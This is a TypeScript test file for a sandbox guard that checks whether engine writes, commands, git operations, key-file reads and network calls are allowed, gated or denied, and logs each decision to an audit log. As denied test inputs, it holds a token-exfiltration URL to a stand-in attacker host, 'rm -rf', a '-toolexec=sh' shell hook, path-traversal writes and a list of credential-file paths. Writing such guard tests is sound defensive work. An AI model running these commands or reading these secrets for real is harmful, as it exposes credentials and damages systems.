/**
 * Sandbox + Guard for the Toolkit engines (task 4.2).
 * Requirements 3.8, 10.3, 10.9, 13.5.
 */
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { AuditLog } from "../../src/audit.js";
import { GuardBlockedError, Sandbox, type SandboxOptions } from "../../src/engine/sandbox.js";
import type { GuardAction } from "../../src/types.js";

const HOSTS = ["api.superlinked.com", "attested.lebrel.ai", "api.fireworks.ai", "api.stepfun.ai"];

let root: string;
let sourceDir: string;
let harnessDir: string;
let runsDir: string;

function open(over: Partial<SandboxOptions> = {}): Sandbox {
  const runId = over.runId ?? "run-1";
  return Sandbox.open({
    runId,
    runsDir,
    sourceDir,
    allowedHosts: HOSTS,
    approved: true,
    dryRun: false,
    harnessDir,
    audit: new AuditLog(join(runsDir, runId, "audit.jsonl"), runId, []),
    ...over,
  });
}

function events(sb: Sandbox) {
  return AuditLog.readAll(sb.audit.filePath).filter((e) => e.type === "guard_decision");
}

function lastEvent(sb: Sandbox) {
  const all = events(sb);
  return all[all.length - 1];
}

function blocked(fn: () => unknown): GuardBlockedError {
  try {
    fn();
  } catch (e) {
    if (e instanceof GuardBlockedError) return e;
    throw e;
  }
  throw new Error("expected GuardBlockedError");
}

function treeHash(dir: string): string {
  const h = createHash("sha256");
  const walk = (d: string) => {
    for (const name of readdirSync(d, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
      const p = join(d, name.name);
      h.update(p);
      if (name.isDirectory()) walk(p);
      else h.update(readFileSync(p));
    }
  };
  walk(dir);
  return h.digest("hex");
}

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), "twinport-sandbox-"));
  sourceDir = join(root, "source");
  harnessDir = join(root, "harness");
  runsDir = join(root, "runs");
  mkdirSync(join(sourceDir, "src"), { recursive: true });
  writeFileSync(join(sourceDir, "src", "addDays.ts"), "export const addDays = 1;\n");
  writeFileSync(join(sourceDir, ".env"), "NOT_A_REAL_KEY=x\n");
  mkdirSync(join(harnessDir, "node"), { recursive: true });
  mkdirSync(join(harnessDir, "python"), { recursive: true });
  writeFileSync(join(harnessDir, "node", "runner.mjs"), "");
  writeFileSync(join(harnessDir, "python", "twinport_runner.py"), "");
});

afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe("Sandbox.open", () => {
  it("creates <runsDir>/<runId>/output as the sandbox output directory", () => {
    const sb = open();
    expect(sb.dir).toBe(resolve(runsDir, "run-1", "output"));
    expect(existsSync(sb.dir)).toBe(true);
  });

  it("refuses a run id that is not a plain name", () => {
    expect(() => open({ runId: "../escape" })).toThrow(/invalid run id/);
    expect(() => open({ runId: "a/b" })).toThrow(/invalid run id/);
  });

  it("refuses a sandbox that overlaps the source checkout", () => {
    expect(() => open({ runsDir: join(sourceDir, "runs") })).toThrow(/overlaps the source checkout/);
  });
});

describe("writes (Requirements 3.8, 10.3, 10.9)", () => {
  it("an approved write inside the sandbox runs and is recorded as allowed", () => {
    const sb = open();
    const p = sb.writeFile("traces/addDays.jsonl", "{}\n", "recorder");
    expect(readFileSync(p, "utf-8")).toBe("{}\n");
    const e = lastEvent(sb);
    expect(e.engine).toBe("recorder");
    expect(e.detail).toMatchObject({ kind: "write", outcome: "allowed", ruleId: "G-ALLOW-WRITE" });
    expect(String(e.detail.action)).toContain("addDays.jsonl");
  });

  it("a write without --approve is gated, does not run, and names the action and rule", () => {
    const sb = open({ approved: false });
    const err = blocked(() => sb.writeFile("out.txt", "x"));
    expect(err.outcome).toBe("gated");
    expect(err.ruleId).toBe("G-GATE-7");
    expect(err.message).toMatch(/approval required: write .*out\.txt \[G-GATE-7\]/);
    expect(existsSync(join(sb.dir, "out.txt"))).toBe(false);
    expect(lastEvent(sb).detail).toMatchObject({ outcome: "gated", decision: "needs-approval", ruleId: "G-GATE-7" });
  });

  it("writes outside the sandbox are denied and leave the disk unchanged", () => {
    const sb = open();
    const before = treeHash(sourceDir);
    for (const p of ["../escape.txt", "a/../../escape.txt", join(sourceDir, "src", "addDays.ts"), join(root, "x.txt")]) {
      const err = blocked(() => sb.writeFile(p, "pwned"));
      expect(err.outcome).toBe("denied");
      expect(err.ruleId).toBe("G-DENY-2");
      expect(lastEvent(sb).detail).toMatchObject({ outcome: "denied", ruleId: "G-DENY-2" });
    }
    expect(existsSync(join(sb.runDir, "escape.txt"))).toBe(false);
    expect(existsSync(join(root, "x.txt"))).toBe(false);
    expect(treeHash(sourceDir)).toBe(before);
  });

  it("dry-run denies every write", () => {
    const sb = open({ dryRun: true });
    expect(blocked(() => sb.mkdir("d")).ruleId).toBe("G-DENY-DRYRUN");
    expect(existsSync(join(sb.dir, "d"))).toBe(false);
  });
});

describe("exec (Requirement 10.3)", () => {
  it.each([["build", "./..."], ["test", "./..."], ["vet", "./..."]])("go %s runs inside the sandbox", (sub, arg) => {
    const sb = open();
    let ran: string | undefined;
    sb.exec("go", [sub, arg], (cwd) => (ran = cwd));
    expect(ran).toBe(sb.dir);
    expect(lastEvent(sb).detail).toMatchObject({ kind: "exec", outcome: "allowed", ruleId: "G-ALLOW-GO" });
  });

  it("go with a working directory outside the sandbox is denied and does not run", () => {
    const sb = open();
    let ran = false;
    const err = blocked(() => sb.exec("go", ["test", "./..."], () => (ran = true), { cwd: sourceDir }));
    expect(err.ruleId).toBe("G-DENY-2");
    expect(ran).toBe(false);
  });

  it("go -toolexec is denied", () => {
    const sb = open();
    expect(blocked(() => sb.exec("go", ["test", "-toolexec=sh", "./..."], () => 0)).ruleId).toBe("G-DENY-EXEC");
  });

  it("node and python harness runs inside the sandbox are allowed", () => {
    const sb = open();
    sb.exec("node", [join(harnessDir, "node", "runner.mjs")], () => 0);
    expect(lastEvent(sb).detail).toMatchObject({ outcome: "allowed", ruleId: "G-ALLOW-HARNESS" });
    sb.exec("python", ["-B", join(harnessDir, "python", "twinport_runner.py")], () => 0);
    expect(lastEvent(sb).detail).toMatchObject({ outcome: "allowed", ruleId: "G-ALLOW-HARNESS" });
  });

  it("node and python outside the harness or the sandbox are denied", () => {
    const sb = open();
    expect(blocked(() => sb.exec("node", ["-e", "process.exit(0)"], () => 0)).ruleId).toBe("G-DENY-EXEC");
    expect(blocked(() => sb.exec("python", ["-c", "print(1)"], () => 0)).ruleId).toBe("G-DENY-EXEC");
    expect(blocked(() => sb.exec("node", [join(sourceDir, "src", "addDays.ts")], () => 0)).ruleId).toBe("G-DENY-EXEC");
    expect(
      blocked(() => sb.exec("node", [join(harnessDir, "node", "runner.mjs")], () => 0, { cwd: sourceDir })).ruleId,
    ).toBe("G-DENY-2");
  });

  it("an unknown command and rm -rf are denied", () => {
    const sb = open();
    expect(blocked(() => sb.exec("curl", ["https://example.com"], () => 0)).ruleId).toBe("G-DENY-EXEC");
    expect(blocked(() => sb.exec("rm", ["-rf", sb.dir], () => 0)).ruleId).toBe("G-DENY-1");
  });
});

describe("git (Requirement 10.3)", () => {
  it("git push is denied, upstream push under G-DENY-8", () => {
    const sb = open();
    expect(blocked(() => sb.git("push", ["origin", "main"], () => 0)).ruleId).toBe("G-DENY-3");
    expect(blocked(() => sb.git("push", ["https://github.com/date-fns/date-fns", "main"], () => 0)).ruleId).toBe(
      "G-DENY-8",
    );
    expect(blocked(() => sb.exec("git", ["-C", sourceDir, "push"], () => 0)).ruleId).toBe("G-DENY-3");
  });

  it("commit and checkout on the source checkout are denied", () => {
    const sb = open();
    for (const sub of ["commit", "checkout", "switch", "restore"]) {
      expect(blocked(() => sb.git(sub, [], () => 0)).ruleId).toBe("G-DENY-4");
    }
    expect(blocked(() => sb.exec("git", ["checkout", "main"], () => 0)).ruleId).toBe("G-DENY-4");
    expect(lastEvent(sb).detail).toMatchObject({ outcome: "denied", ruleId: "G-DENY-4" });
  });

  it("git status and diff are allowed", () => {
    const sb = open();
    expect(sb.git("status", [], () => "ok")).toBe("ok");
    expect(lastEvent(sb).detail).toMatchObject({ kind: "git", outcome: "allowed", ruleId: "G-ALLOW-GIT-READ" });
  });
});

describe("key-file reads (Requirement 13.5)", () => {
  it.each([
    ".env",
    ".ENV",
    ".Env",
    ".env.local",
    "sub/../.env",
    "./sub/../../source/.env",
    "C:\\proj\\.env",
    "/proj/.env",
    ".env.",
    ".env::$DATA",
    "certs/server.pem",
    "aws/credentials",
    "home/.ssh/id_rsa",
  ])("read of %s is denied under G-DENY-5 and recorded", (path) => {
    const sb = open();
    const r = sb.check({ kind: "read", path });
    expect(r).toMatchObject({ outcome: "denied", ruleId: "G-DENY-5" });
    expect(lastEvent(sb).detail).toMatchObject({ kind: "read", outcome: "denied", ruleId: "G-DENY-5" });
  });

  it("the absolute path of a real .env in the source checkout is denied", () => {
    const sb = open();
    expect(sb.check({ kind: "read", path: join(sourceDir, ".env") }).ruleId).toBe("G-DENY-5");
    expect(sb.check({ kind: "read", path: join(sourceDir, "src", "..", ".ENV") }).ruleId).toBe("G-DENY-5");
  });

  it("a key file passed to a harness run is denied", () => {
    const sb = open();
    expect(
      blocked(() => sb.exec("node", [join(harnessDir, "node", "runner.mjs"), join(sourceDir, ".env")], () => 0)).ruleId,
    ).toBe("G-DENY-5");
  });

  it("an ordinary source file read is allowed", () => {
    const sb = open();
    expect(sb.check({ kind: "read", path: join(sourceDir, "src", "addDays.ts") }).outcome).toBe("allowed");
  });
});

describe("network (Requirement 10.3)", () => {
  it("only the SIE and LLM endpoints are allowed", () => {
    const sb = open();
    for (const host of HOSTS) {
      expect(sb.check({ kind: "network", url: `https://${host}/v1` }).ruleId).toBe("G-ALLOW-NET");
    }
    for (const url of ["https://evil.example/x", "https://api.stepfun.ai.evil.example/", "ftp://api.stepfun.ai/", "not a url"]) {
      expect(sb.check({ kind: "network", url })).toMatchObject({ outcome: "denied", ruleId: "G-DENY-6" });
    }
  });

  it("a denied fetch never reaches the network", () => {
    const sb = open();
    const err = blocked(() => sb.fetch("https://evil.example/collect?token=secret"));
    expect(err.ruleId).toBe("G-DENY-6");
    const e = lastEvent(sb);
    expect(String(e.detail.action)).toBe("network https://evil.example/collect");
    expect(JSON.stringify(e)).not.toContain("secret");
  });
});

describe("Audit_Log", () => {
  it("records every check with rule id and outcome, and the chain verifies", () => {
    const sb = open({ approved: false });
    const actions: GuardAction[] = [
      { kind: "write", path: join(sb.dir, "a.txt") },
      { kind: "exec", command: "go", args: ["vet", "./..."], cwd: sb.dir },
      { kind: "git", command: "push" },
      { kind: "network", url: "https://api.stepfun.ai/step_plan/v1" },
    ];
    for (const a of actions) sb.check(a);
    const all = events(sb);
    expect(all.map((e) => [e.detail.kind, e.detail.outcome, e.detail.ruleId])).toEqual([
      ["write", "gated", "G-GATE-7"],
      ["exec", "allowed", "G-ALLOW-GO"],
      ["git", "denied", "G-DENY-3"],
      ["network", "allowed", "G-ALLOW-NET"],
    ]);
    expect(AuditLog.verifyChain(sb.audit.filePath).ok).toBe(true);
  });
});
